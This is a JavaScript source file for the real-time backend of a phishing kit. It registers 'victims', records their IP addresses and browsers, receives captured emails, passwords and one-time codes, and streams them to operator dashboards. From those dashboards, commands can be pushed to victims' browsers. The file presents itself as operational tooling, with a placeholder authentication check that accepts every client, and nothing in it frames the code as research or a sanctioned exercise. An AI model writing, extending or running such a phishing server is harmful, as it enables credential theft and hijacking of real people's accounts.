/**
 * WebSocket Integration for Phishing Operations
 * Handles real-time communication between victims, backend, and dashboard
 */

const WebSocket = require('ws');
const crypto = require('crypto');
const PhishingFlowManager = require('./phishing-flow-manager');

class WebSocketManager {
    constructor(server, options = {}) {
        this.wss = new WebSocket.Server({ server });
        this.flowManager = new PhishingFlowManager();
        this.clients = new Map();
        this.dashboards = new Map();
        this.options = {
            heartbeatInterval: 30000,
            cleanupInterval: 60000,
            maxConnections: 1000,
            ...options
        };

        this.setupWebSocketServer();
        this.startMaintenanceIntervals();
    }

    setupWebSocketServer() {
        this.wss.on('connection', (ws, req) => {
            // Generate unique client ID
            const clientId = crypto.randomBytes(16).toString('hex');
            
            // Extract client info
            const clientInfo = this.extractClientInfo(req);
            
            // Store client connection
            this.clients.set(clientId, {
                ws,
                info: clientInfo,
                connectedAt: Date.now(),
                lastActivity: Date.now(),
                isAlive: true
            });

            // Set up message handling
            this.setupMessageHandlers(ws, clientId);
            
            // Set up connection monitoring
            this.setupConnectionMonitoring(ws, clientId);
            
            // Send welcome message
            this.sendWelcome(ws, clientId);
        });
    }

    extractClientInfo(req) {
        return {
            ip: req.socket.remoteAddress,
            userAgent: req.headers['user-agent'],
            origin: req.headers.origin,
            timestamp: new Date().toISOString()
        };
    }

    setupMessageHandlers(ws, clientId) {
        ws.on('message', async (message) => {
            try {
                const data = JSON.parse(message);
                await this.handleMessage(clientId, data);
            } catch (error) {
                console.error('Error handling message:', error);
                this.sendError(ws, 'Invalid message format');
            }
        });
    }

    setupConnectionMonitoring(ws, clientId) {
        // Set up ping-pong
        ws.on('pong', () => {
            const client = this.clients.get(clientId);
            if (client) {
                client.isAlive = true;
                client.lastActivity = Date.now();
            }
        });

        // Handle close
        ws.on('close', () => {
            this.handleDisconnection(clientId);
        });

        // Handle errors
        ws.on('error', (error) => {
            console.error(`WebSocket error for client ${clientId}:`, error);
            this.handleDisconnection(clientId);
        });
    }

    async handleMessage(clientId, message) {
        const client = this.clients.get(clientId);
        if (!client) return;

        // Update activity timestamp
        client.lastActivity = Date.now();

        switch (message.type) {
            case 'auth':
                await this.handleAuth(clientId, message.data);
                break;
            case 'victim_connected':
                await this.handleVictimConnection(clientId, message.data);
                break;
            case 'credentials':
                await this.handleCredentials(clientId, message.data);
                break;
            case 'behavior':
                await this.handleBehavior(clientId, message.data);
                break;
            case 'command':
                await this.handleCommand(clientId, message.data);
                break;
            case 'dashboard_subscribe':
                await this.handleDashboardSubscription(clientId, message.data);
                break;
            default:
                this.sendError(client.ws, 'Unknown message type');
        }
    }

    async handleAuth(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client) return;

        // Verify auth token or credentials
        const isValid = await this.verifyAuth(data);
        if (!isValid) {
            this.sendError(client.ws, 'Authentication failed');
            return;
        }

        client.authenticated = true;
        client.type = data.type; // 'victim' or 'dashboard'

        this.sendSuccess(client.ws, {
            type: 'auth_success',
            clientId
        });
    }

    async handleVictimConnection(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client || !client.authenticated) return;

        // Process new victim
        const victimId = await this.flowManager.handleNewVictim({
            ...data,
            clientId,
            connectionInfo: client.info
        });

        // Update client record
        client.victimId = victimId;

        // Notify dashboards
        this.broadcastToDashboards({
            type: 'victim_connected',
            data: {
                victimId,
                info: client.info,
                timestamp: new Date().toISOString()
            }
        });
    }

    async handleCredentials(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client || !client.authenticated) return;

        // Process credentials
        const result = await this.flowManager.processCredentials(data);

        // Notify dashboards
        this.broadcastToDashboards({
            type: 'credentials_captured',
            data: {
                victimId: client.victimId,
                timestamp: new Date().toISOString(),
                type: data.type // 'email', 'password', or 'code'
            }
        });
    }

    async handleBehavior(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client || !client.authenticated) return;

        // Track behavior
        await this.flowManager.trackBehavior(client.victimId, data);

        // Notify dashboards if behavior is significant
        if (this.isSignificantBehavior(data)) {
            this.broadcastToDashboards({
                type: 'significant_behavior',
                data: {
                    victimId: client.victimId,
                    behavior: data,
                    timestamp: new Date().toISOString()
                }
            });
        }
    }

    async handleCommand(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client || !client.authenticated || client.type !== 'dashboard') return;

        const { targetId, command } = data;
        const targetClient = this.findClientByVictimId(targetId);
        
        if (targetClient) {
            this.sendToClient(targetClient.ws, {
                type: 'command',
                data: command
            });
        }
    }

    async handleDashboardSubscription(clientId, data) {
        const client = this.clients.get(clientId);
        if (!client || !client.authenticated) return;

        // Register as dashboard
        this.dashboards.set(clientId, {
            subscriptions: data.subscriptions || ['all'],
            lastActivity: Date.now()
        });

        // Send initial state
        this.sendInitialState(client.ws);
    }

    // Utility methods
    sendWelcome(ws, clientId) {
        this.sendToClient(ws, {
            type: 'welcome',
            data: {
                clientId,
                timestamp: new Date().toISOString(),
                serverInfo: {
                    version: '2.0.0',
                    features: ['real-time-tracking', 'behavior-analysis', 'command-execution']
                }
            }
        });
    }

    sendToClient(ws, message) {
        if (ws.readyState === WebSocket.OPEN) {
            ws.send(JSON.stringify(message));
        }
    }

    broadcastToDashboards(message) {
        this.dashboards.forEach((dashboard, clientId) => {
            const client = this.clients.get(clientId);
            if (client && client.ws.readyState === WebSocket.OPEN) {
                this.sendToClient(client.ws, message);
            }
        });
    }

    sendError(ws, message) {
        this.sendToClient(ws, {
            type: 'error',
            error: message,
            timestamp: new Date().toISOString()
        });
    }

    sendSuccess(ws, data) {
        this.sendToClient(ws, {
            type: 'success',
            data,
            timestamp: new Date().toISOString()
        });
    }

    // Maintenance methods
    startMaintenanceIntervals() {
        // Heartbeat interval
        setInterval(() => {
            this.checkConnections();
        }, this.options.heartbeatInterval);

        // Cleanup interval
        setInterval(() => {
            this.cleanupInactiveConnections();
        }, this.options.cleanupInterval);
    }

    checkConnections() {
        this.clients.forEach((client, clientId) => {
            if (!client.isAlive) {
                this.handleDisconnection(clientId);
                return;
            }

            client.isAlive = false;
            client.ws.ping();
        });
    }

    cleanupInactiveConnections() {
        const now = Date.now();
        this.clients.forEach((client, clientId) => {
            const inactiveTime = now - client.lastActivity;
            if (inactiveTime > 5 * 60 * 1000) { // 5 minutes
                this.handleDisconnection(clientId);
            }
        });
    }

    handleDisconnection(clientId) {
        const client = this.clients.get(clientId);
        if (!client) return;

        // Close WebSocket if still open
        if (client.ws.readyState === WebSocket.OPEN) {
            client.ws.terminate();
        }

        // Remove from tracking
        this.clients.delete(clientId);
        this.dashboards.delete(clientId);

        // If it was a victim, notify dashboards
        if (client.victimId) {
            this.broadcastToDashboards({
                type: 'victim_disconnected',
                data: {
                    victimId: client.victimId,
                    timestamp: new Date().toISOString()
                }
            });
        }
    }

    // Helper methods
    findClientByVictimId(victimId) {
        for (const [clientId, client] of this.clients) {
            if (client.victimId === victimId) {
                return client;
            }
        }
        return null;
    }

    isSignificantBehavior(behavior) {
        // Define criteria for significant behavior
        const significantActions = [
            'input_complete',
            'navigation',
            'error_attempt',
            'suspicious_activity'
        ];
        return significantActions.includes(behavior.action);
    }

    async verifyAuth(data) {
        // Implement your authentication logic here
        return true; // Placeholder
    }

    async sendInitialState(ws) {
        // Get current state
        const state = {
            activeVictims: Array.from(this.clients.values())
                .filter(client => client.victimId)
                .map(client => ({
                    victimId: client.victimId,
                    info: client.info,
                    connectedAt: client.connectedAt
                })),
            statistics: await this.flowManager.getStatistics()
        };

        this.sendToClient(ws, {
            type: 'initial_state',
            data: state
        });
    }
}

module.exports = WebSocketManager;